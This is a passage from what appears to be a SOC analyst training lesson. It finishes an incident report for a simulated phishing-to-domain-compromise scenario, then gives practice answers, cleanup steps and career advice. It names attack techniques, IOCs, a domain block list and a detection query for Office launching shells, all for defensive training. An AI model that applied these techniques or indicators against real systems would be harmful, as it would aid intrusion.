| Account | svc_bkp (Domain Admins) | Attacker-created | 10:52 | 4720 / 4728 |
| Email | payroll-notice@meridian-freight-hr.test (198.51.100.140) | Phishing sender | 09:12 | EmailEvents |
| IP | 198.51.100.23 / 198.51.100.200 | SSH brute force + webshell / Nikto | 01:10-02:30 | linux, nginx |
| IP | 198.51.100.77 | Password spray (NL) | 05:00-05:04 | SigninLogs |
| User agent | Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0) / python-requests/2.31.0 / BAV2ROPC | C2 / webshell client / legacy auth | | Zeek, nginx, SigninLogs |

##### 5. ATT&CK mapping (v20.1)

| Tactic | Technique | What happened | Detected by |
|---|---|---|---|
| Reconnaissance | T1595.002 | Nikto | Sigma, Suricata 9000007, Wazuh 100211 |
| Initial Access | T1566.001, T1078.003, T1078.004 | Phish; deploy over SSH; a.okafor over SMTP | Sentinel phishing rule; Wazuh 40112; Sentinel spray-success rule |
| Execution | T1204.002, T1059.003, T1059.001, T1569.002 | Macro, cmd, PowerShell, PsExec service | Sigma office/encoded/PsExec; **T1059.003 gap** |
| Persistence | T1547.001, T1053.005, T1136.002, T1098, T1505.003 | Run key, task, svc_bkp, webshell | Sigma; Wazuh 100150, 100210, 100220 |
| Privilege Escalation | T1548.002 | fodhelper UAC bypass | Sigma, Wazuh 100120 |
| Stealth | T1070.004, T1078.002 | Dump deleted; valid domain accounts | **gaps** |
| Defense Impairment | T1685, T1685.005 | Defender off; log cleared | Sigma, Defender, Wazuh 100112 / 100151 |
| Credential Access | T1003.001, T1110.001, T1110.003 | LSASS dump; SSH brute force; spray | Sigma; Wazuh 100111 / 100130, 5763; Sentinel spray |
| Discovery | T1033, T1016, T1069.002, T1482, T1135 | whoami, ipconfig, net group, nltest, net view | Sigma (net group, nltest); **T1033 / T1016 / T1135 gaps** |
| Lateral Movement | T1570, T1021.002 | pe.exe staged; SMB / ADMIN$ | Sigma PsExec rules; **T1570 gap** |
| Collection | T1560.001 | rar -hp | Sigma |
| Command and Control | T1071.001, T1105 | HTTP beacon; downloads | Suricata 9000001-3, RITA, Sentinel TI + beaconing |
| Exfiltration | T1041, T1048.003 | 3.2 MB to the C2; DNS tunnel | Suricata 9000009 / 9000004, Zeek notice, Wazuh 100141 |

##### 6. Response actions

**6.1 Containment** (coordinated window for INC-A)

| Order | Action | Target | Why |
|---|---|---|---|
| 1 | Isolate (Defender "Full") | WS-FIN-07, SRV-FILE-01 | Active C2 and exfil host; keep forensic state (no reboot) |
| 2 | Disable account | svc_bkp | Attacker Domain Admin |
| 3 | Reset password (krbtgt twice later), revoke sessions | m.reyes, j.harlow | Dumped / exposed on a command line |
| 4 | Block at the firewall + DNS sinkhole | 203.0.113.0/24, *.cloudmetrics-api.test, *.dropzone-share.test, *.exfil-dns.test | Cut C2, stager, exfiltration |
| 5 | Block outbound DNS except from DC01 | Perimeter | Closes the DNS tunnel path |
| INC-B | Block 198.51.100.23 / .200; disable `deploy`; isolate WEB-01; snapshot disk | WEB-01 | Webshell, miner |
| INC-C | Disable a.okafor, revoke sessions, reset password; block 198.51.100.77; check inbox rules / forwarding / sent items | Entra ID / Exchange Online | Mailbox takeover |

**6.2 Eradication**
- WS-FIN-07: remove the Run key, the scheduled task and the implant, then **reimage** (admin-level compromise).
- SRV-FILE-01: remove PSEXESVC, `C:\PerfLogs\q4.rar`, `dnsx.ps1`. Rebuild; review the Finance share permissions.
- Domain: delete svc_bkp, review all privileged groups and recent 4720/4728 events, **reset krbtgt twice**
  (with replication time in between), reset all admin and service accounts whose credentials touched WS-FIN-07.
- WEB-01: remove `img.php` and `/tmp/.x`, check crontabs, systemd units and authorized_keys, rotate the
  secrets in `config.php`; rebuild from a known-good image.
- Purge the phishing email from all mailboxes (by sender and SHA256).

**6.3 Recovery**
Restore from clean images, re-enable Defender with tamper protection, reconnect after a 48-hour watch
(beacons, DNS volume, new admin logons). Monitor svc_bkp-style account creation and the IOCs for 30 days.

##### 7. Root cause and contributing factors

- **Root cause (INC-A):** a macro-enabled attachment from the internet was allowed to run, and the user had
  local admin rights.
- **Contributing:** domain-admin-capable credentials exposed on a workstation (admin RDP to a Finance PC; no
  tiering, Credential Guard or LAPS); Defender could be turned off by a local admin (no tamper protection);
  outbound DNS to any resolver allowed; the 09:31 alert was not triaged during the day.
- **Root cause (INC-B):** password authentication on an internet-facing SSH server with a guessable
  password; `deploy` had sudo rights to write into the web root.
- **Root cause (INC-C):** legacy authentication (SMTP AUTH) enabled for users, so MFA did not apply.

##### 8. Lessons learned and recommendations

The nine findings from step 14 (admin RDP / tiering, local admin rights, internet macros, legacy auth,
SSH passwords, DNS egress, Defender tampering, detection gaps and the beaconing rule, no response to the
09:31 alert), each with owner and priority.

##### 9. Appendices

- **A. Queries:** the queries in steps 1-14 of this lesson, each with what it proves.
- **B. Alerts:** SOAR export (`GET http://localhost:5000/api/cases`), Sentinel `SecurityIncident` /
  `SecurityAlert`, Wazuh `wazuh-alerts-*` level 10 and above.
- **C. Evidence:** pcap `data\out\network\lab.pcap`, Zeek/Suricata output, decoded samples hashed in
  `samples\manifest.json`, YARA matches.
- **D. Glossary:** *C2*: the attacker's remote control channel; *LSASS*: the Windows process holding logon
  credentials; *PsExec*: an admin tool that runs commands on another PC; *legacy authentication*: old
  email sign-in methods that cannot use MFA; *webshell*: a web page that runs commands on the server for
  whoever calls it.

</details>

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `Copy-Item docs\templates\incident-report.md $HOME\Documents\...` | (Before you start) copies the template so the original stays clean. `$HOME` is `C:\Users\omara`. |
| `.\lab facts` | Prints the `facts` part of `data\out\scenario.json`: the ground truth of the scenario. |
| `.\lab facts --all` | The whole scenario file, every generated event's metadata included. |
| Report sections 1-9 | Follow [incident-report.md](../docs/templates/incident-report.md): summary, timeline, scope, IOCs, ATT&CK, actions, root cause, lessons learned, appendices. |

**How this leads to the next step.** You have worked a real-looking incident from the first alert to the
final report. Next is turning that into your career story.

---

## What you learned

- The NIST SP 800-61 Rev. 3 model: preparation (Govern, Identify, Protect) before; **Detect**, **Respond**
  (manage, analyse, mitigate, report) and **Recover** during and after; **Improve** throughout.
- Prioritise incidents by privilege gained, data at risk, attacker still active and number of assets, not by
  alert count.
- INC-A in one line: phishing (09:12) to macro (09:31) to implant and C2 to UAC bypass, Defender off, LSASS
  dump (10:15) to PsExec with a stolen admin password (10:38) to a Domain Admin backdoor (10:52) to Finance
  data out over DNS (11:20-11:47) to log clearing (11:55), still beaconing at midnight.
- INC-B: Nikto, SSH brute force, `deploy` compromised, webshell, cryptominer from 203.0.113.80. INC-C: a
  password spray that succeeded once over legacy authentication, where MFA cannot apply.
- Facts versus assessments: the shared stager IP is a fact; "one actor or two" is a low-confidence assessment.
- Containment of a domain compromise must be coordinated; eradication includes krbtgt; recovery includes
  watching before reconnecting.
- A report states evidence, separates assessments, uses UTC, and ends with owned, prioritised improvements.

## Practice on your own

**1. Your lead asks: "Did the attacker get in through any other mailbox?" Write a query that answers it
from the email and process data, and give the answer.**

<details><summary>Answer</summary>

Check every recipient's device for the attachment being opened, and for any child process of Office:

```kql
DeviceProcessEvents
| where InitiatingProcessFileName in~ ("excel.exe", "winword.exe", "outlook.exe")
| where FileName in~ ("cmd.exe", "powershell.exe", "wscript.exe", "mshta.exe")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName
```
<!-- expect: ws-fin-07.meridian.local; j.harlow; cmd.exe -->

One row: WS-FIN-07, j.harlow, Excel starting cmd.exe. No other device ran a shell from Office, and step 4
showed no other device opened the attachment. Answer: no, only j.harlow's PC.
</details>

**2. The CISO asks for the dwell time of INC-B. Give it with the evidence.**

<details><summary>Answer</summary>

First malicious event: the Nikto scan at 01:10:04 (or, for the intrusion itself, the brute force at
02:00:12; the first success was 02:06:31). Detection: Splunk and Wazuh alerts existed in the data (SSH brute
force, webshell commands from 02:15), but no one responded until the next morning. So: detected within
minutes, responded to after more than a day. Say which start point you used: in a report, both "first
activity" and "first successful access" are useful.
</details>

**3. Which three IOCs would you send to a partner company first, and in what form? Why those?**

<details><summary>Answer</summary>

The ones most useful to others and least likely to cause false positives: the C2 domain
`sync.cloudmetrics-api.test` with its IP `203.0.113.66`, the implant hash
`88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987`, and the phishing sender
`payroll-notice@meridian-freight-hr.test` with the attachment hash `f709218d...89bdf0`. Share them as a
STIX bundle or in your sharing platform's format (for example MISP), labelled TLP:AMBER, with context
(first/last seen, what each one is). Avoid sending internal names (hosts, users): partners can't use them
and they are sensitive.
</details>

**4. Write the three-sentence status update you would post in the incident channel at 10:00 on the
morning after.**

<details><summary>Answer</summary>

"INC-2026-1209: we confirmed a phishing-led compromise of WS-FIN-07 that reached the Finance file server and
Domain Admin level (backdoor account svc_bkp); Finance share data was exfiltrated via DNS yesterday
11:20-11:47 UTC, and the C2 was still active at midnight. Coordinated containment (isolate WS-FIN-07 and
SRV-FILE-01, disable svc_bkp, reset m.reyes and j.harlow, block 203.0.113.0/24 and outbound DNS) is planned
for 10:30 UTC and needs IT ops on the call. Separately, WEB-01 (webshell + miner) and a.okafor's mailbox
(legacy-auth spray) are being contained now; next update 11:00 UTC."
</details>

## Clean up

When you are done with this lesson, in PowerShell in `C:\Users\omara\soc-lab`:

```powershell
.\lab lesson stop 15
```

This stops every service this lesson started (Splunk, the KQL engine, Wazuh and the SOAR), resets the
lesson state (the SOAR cases, the simulated block, isolate and disable lists, and any live-attack
containers) and frees the memory. Your data is kept, so the next start is quick.
`.\lab lesson stop 15 --wipe` also deletes the stored data, so the next start rebuilds everything from
scratch. Your report in `Documents\INC-2026-1209-report.md` is outside the lab and is not touched.

## Where to go next

You have finished the course. Ways to turn it into a job:

- **Close a gap with a tested rule.** Pick one gap from the ATT&CK mapping (T1570 tool transfer, T1078.002
  valid accounts, or discovery via `cmd /c`), write the Sigma rule (lesson 09), add its expectation and run
  the tests (lesson 14), and open a pull request on your own GitHub repo when you publish it.
- **Build your portfolio.** Publish the lab privately first (lesson 14, step 10), then make it public with
  your incident report, your playbooks (lesson 12) and your rules. A reviewer can run your tests.
- **Practise the interview story.** Tell INC-A in two minutes using STAR (situation, task, action, result):
  how you prioritised, the three queries that proved the chain, the containment you coordinated, and one
  lesson learned. Expect questions such as "What is the difference between a true positive and a benign
  true positive?", "How would you detect lateral movement with PsExec?", "Why can't MFA stop legacy
  authentication?", "What do you do first when you find a Domain Admin you don't recognise?" and "How do
  you know an AI-written query is right?". Every one of them has an answer in this course.
- **Certifications and next skills.** Entry-level SOC roles often ask for CompTIA Security+ or CySA+,
  Microsoft SC-200 (Sentinel and Defender, KQL) or Splunk Core Certified User/Power User (SPL). You have
  already practised the skills behind them here. Next topics: memory forensics, cloud logging (AWS
  CloudTrail, Azure activity logs) and threat-intel platforms.
- **Keep the habit.** Re-run `.\lab lesson start 15` in a month and work the day again without the
  lesson: time yourself, and write the report from scratch.
